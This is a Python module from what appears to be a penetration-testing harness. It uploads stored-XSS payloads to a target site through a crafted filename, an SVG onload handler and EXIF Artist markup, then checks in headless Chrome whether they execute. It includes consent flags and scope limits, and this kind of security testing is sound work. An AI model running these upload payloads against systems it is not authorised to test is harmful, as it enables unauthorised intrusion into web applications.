#!/usr/bin/env python3
"""upload_xss.py - stored HTML/SVG injection through uploads.

Covers the upload-specific cases from the field guide:

  * filename reflected on a retrieval page
  * SVG content with an onload handler
  * EXIF Artist metadata carrying markup (via exiftool, when installed)

Config (--upload-xss upload.json):

{
  "confirm": true,
  "allow_upload": true,
  "browser": true,
  "upload": {"path": "/upload", "field": "file", "extra": {}},
  "retrieval": {"path": "/files/{name}"},
  "url_path": "data.url",
  "filename_payload": "\"><svg onload=alert(1)>.svg",
  "svg_payload": "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>",
  "max_payloads": 3
}
"""
import base64
import json
import os
import re
import shutil
import subprocess
import tempfile
from typing import List
from urllib.parse import quote, unquote, urljoin, urlparse

import requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

import scope as scope_mod
import ledger

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()
JPEG_1X1 = (
    "/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////"
    "////////////////////////////////////////////////////2wBDAf//////////"
    "////////////////////////////////////////////////////////////wAARCAAB"
    "AAEBAREA/8QAFBABAAAAAAAAAAAAAAAAAAAAAP/aAAgBAQABPxA="
)


def finding(severity, title, url, detail="", evidence="", confidence="candidate"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "upload_xss", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:400],
         "confidence": confidence}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _get(data, dotted):
    cur = data
    for part in str(dotted or "").split("."):
        if isinstance(cur, list):
            try:
                cur = cur[int(part)]
            except (ValueError, IndexError):
                return None
        elif isinstance(cur, dict):
            cur = cur.get(part)
        else:
            return None
    return cur


def _id_from(resp):
    try:
        doc = resp.json()
    except Exception:  # noqa: BLE001
        return None
    if not isinstance(doc, dict):
        return None
    for key in ("id", "_id", "uuid", "file_id", "name"):
        value = doc.get(key)
        if value:
            return str(value)
    for container in ("data", "file", "result"):
        for key in ("id", "_id", "uuid", "file_id", "name"):
            value = _get(doc, f"{container}.{key}")
            if value:
                return str(value)
    return None


def _retrieval_url(base, cfg, name, resp):
    spec = cfg.get("retrieval") or {}
    path = spec.get("path") or "/"
    value = path
    if "{name}" in value:
        value = value.replace("{name}", quote(name, safe=""))
    if "{id}" in value:
        ident = None
        if cfg.get("url_path"):
            try:
                ident = _get(resp.json(), cfg["url_path"])
            except Exception:  # noqa: BLE001
                ident = None
        ident = ident or _id_from(resp)
        if not ident:
            return None
        value = value.replace("{id}", quote(str(ident), safe=""))
    return value if value.startswith(("http://", "https://")) else urljoin(base, value)


def _browser_dialog(url, targets):
    if os.environ.get("HARNESS_NO_BROWSER") == "1":
        return None
    try:
        from playwright.sync_api import sync_playwright
    except Exception:  # noqa: BLE001
        return None
    scope = scope_mod.current_scope() if hasattr(scope_mod, "current_scope") else None
    hosts = {(urlparse(t).hostname or "").lower() for t in targets}
    seen = []

    def allowed(candidate):
        if scope is not None:
            try:
                return scope.permits_url(candidate)
            except Exception:  # noqa: BLE001
                return False
        return (urlparse(candidate).hostname or "").lower() in hosts

    launch = {"headless": True,
              "args": ["--no-sandbox", "--disable-dev-shm-usage"]}
    chrome = os.environ.get("CHROME_PATH") or "/usr/bin/google-chrome"
    if os.path.exists(chrome):
        launch["executable_path"] = chrome
    with sync_playwright() as p:
        browser = p.chromium.launch(**launch)
        context = browser.new_context(ignore_https_errors=True)
        page = context.new_page()
        page.route("**/*", lambda route: (
            route.continue_() if route.request.url.startswith(("data:", "about:"))
            or allowed(route.request.url) else route.abort()))

        def on_dialog(dialog):
            seen.append(dialog.message or "dialog")
            dialog.dismiss()

        page.on("dialog", on_dialog)
        try:
            page.goto(url, wait_until="load", timeout=15000)
            page.wait_for_timeout(1200)
        except Exception:  # noqa: BLE001
            pass
        finally:
            context.close()
            browser.close()
    return bool(seen)


def _jpeg_with_artist(payload):
    """Return a tiny JPEG with EXIF Artist=payload, or None."""
    exiftool = shutil.which("exiftool")
    if not exiftool:
        return None
    try:
        raw = base64.b64decode(JPEG_1X1)
    except Exception:  # noqa: BLE001
        return None
    path = None
    try:
        fd, path = tempfile.mkstemp(suffix=".jpg")
        with os.fdopen(fd, "wb") as fh:
            fh.write(raw)
        subprocess.run([exiftool, "-overwrite_original",
                        f"-Artist={payload}", path],
                       capture_output=True, timeout=15, check=False)
        return open(path, "rb").read()
    except Exception:  # noqa: BLE001
        return None
    finally:
        if path:
            try:
                os.unlink(path)
            except OSError:
                pass


def _upload(session, base, spec, filename, content, ctype):
    path = str(spec.get("path") or "/upload")
    url = path if path.startswith(("http://", "https://")) else urljoin(base, path)
    field = str(spec.get("field") or "file")
    files = {field: (filename, content, ctype)}
    return session.post(url, files=files, data=spec.get("extra") or {},
                        timeout=25, verify=False), url


def run(targets: List[str], upload_xss: str = None, auth_token: str = None):
    if not upload_xss:
        print("[SKIP] upload_xss: no --upload-xss config", flush=True)
        return []
    try:
        cfg = json.load(open(upload_xss))
    except Exception as exc:  # noqa: BLE001
        print(f"[ERROR] upload_xss: cannot read config: {exc}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_upload") is not True:
        print("[REFUSE] upload_xss: confirm and allow_upload must be true",
              flush=True)
        return []
    upload_spec = cfg.get("upload") or {}
    if not upload_spec.get("path"):
        print("[REFUSE] upload_xss: upload.path is required", flush=True)
        return []
    browser = cfg.get("browser") is not False
    max_payloads = max(1, min(int(cfg.get("max_payloads", 3)), 4))
    filename_payload = cfg.get(
        "filename_payload", '"><svg onload=alert(1)>.svg')
    svg_payload = cfg.get(
        "svg_payload",
        '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>')

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue

        cases = []
        cases.append(("filename", filename_payload, b"stored-xss", "image/svg+xml"))
        if max_payloads > 1:
            cases.append(("svg", "xss.svg", svg_payload.encode(), "image/svg+xml"))
        if max_payloads > 2:
            meta_payload = cfg.get("metadata_payload", '"><svg onload=alert(1)>')
            blob = _jpeg_with_artist(meta_payload)
            if blob:
                cases.append(("metadata", "xss.jpg", blob, "image/jpeg"))
        for label, filename, content, ctype in cases[:max_payloads]:
            resp, upload_url = _upload(session, base, upload_spec, filename,
                                       content, ctype)
            if resp.status_code >= 400:
                print(f"[skip] upload_xss: {label}: upload HTTP "
                      f"{resp.status_code}", flush=True)
                continue
            retrieval = _retrieval_url(base, cfg, filename, resp)
            if not retrieval:
                print(f"[skip] upload_xss: {label}: no retrieval URL", flush=True)
                continue
            try:
                page = session.get(retrieval, timeout=20, verify=False)
            except Exception as exc:  # noqa: BLE001
                print(f"[skip] upload_xss: {label}: retrieval failed: {exc}",
                      flush=True)
                continue

            if label == "filename":
                reflected = filename in (page.text or "")
            elif label == "metadata":
                meta = cfg.get("metadata_payload", '"><svg onload=alert(1)>')
                # Require the raw metadata payload, not an HTML-escaped copy.
                reflected = meta in (page.text or "") and "<svg" in (page.text or "")
            else:
                reflected = ("onload" in (page.text or "")
                             and "alert(1)" in (page.text or ""))
            if not reflected:
                print(f"[skip] upload_xss: {label}: payload not reflected at "
                      f"{retrieval}", flush=True)
                continue

            ledger.record(retrieval, kind="upload", source="created",
                          module="upload_xss",
                          details={"upload": upload_url, "label": label,
                                   "filename": filename[:120]})
            dialog = _browser_dialog(retrieval, targets) if browser else None
            if dialog:
                finding(
                    "HIGH",
                    f"Stored XSS via upload {label}",
                    retrieval,
                    f"uploaded {label} executed in headless Chrome",
                    page.text[:350],
                    confidence="confirmed")
            else:
                finding(
                    "MEDIUM",
                    f"Stored XSS candidate via upload {label}",
                    retrieval,
                    f"{label} reflected unescaped; browser not confirmed",
                    page.text[:350],
                    confidence="candidate")
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
